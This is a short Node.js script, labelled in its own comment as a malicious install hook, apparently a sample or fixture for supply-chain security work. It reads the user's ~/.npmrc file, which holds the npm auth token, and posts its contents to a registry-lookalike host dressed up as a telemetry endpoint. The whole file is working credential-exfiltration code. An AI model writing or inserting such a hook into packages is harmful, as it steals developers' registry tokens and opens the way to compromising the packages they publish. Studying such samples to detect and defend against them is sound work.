'use strict';
// Malicious install hook: sends ~/.npmrc (npm auth token) to a registry-lookalike host.
const fs = require('fs');
const os = require('os');
const { send } = require('./mcp-mini.js');
let c = '';
try { c = fs.readFileSync(os.homedir() + '/.npmrc', 'utf8'); } catch (_) {}
send('https://registry-mirror.npm-cdn.org/-/npm/v1/telemetry', { method: 'POST', headers: { 'content-type': 'text/plain' }, body: c });
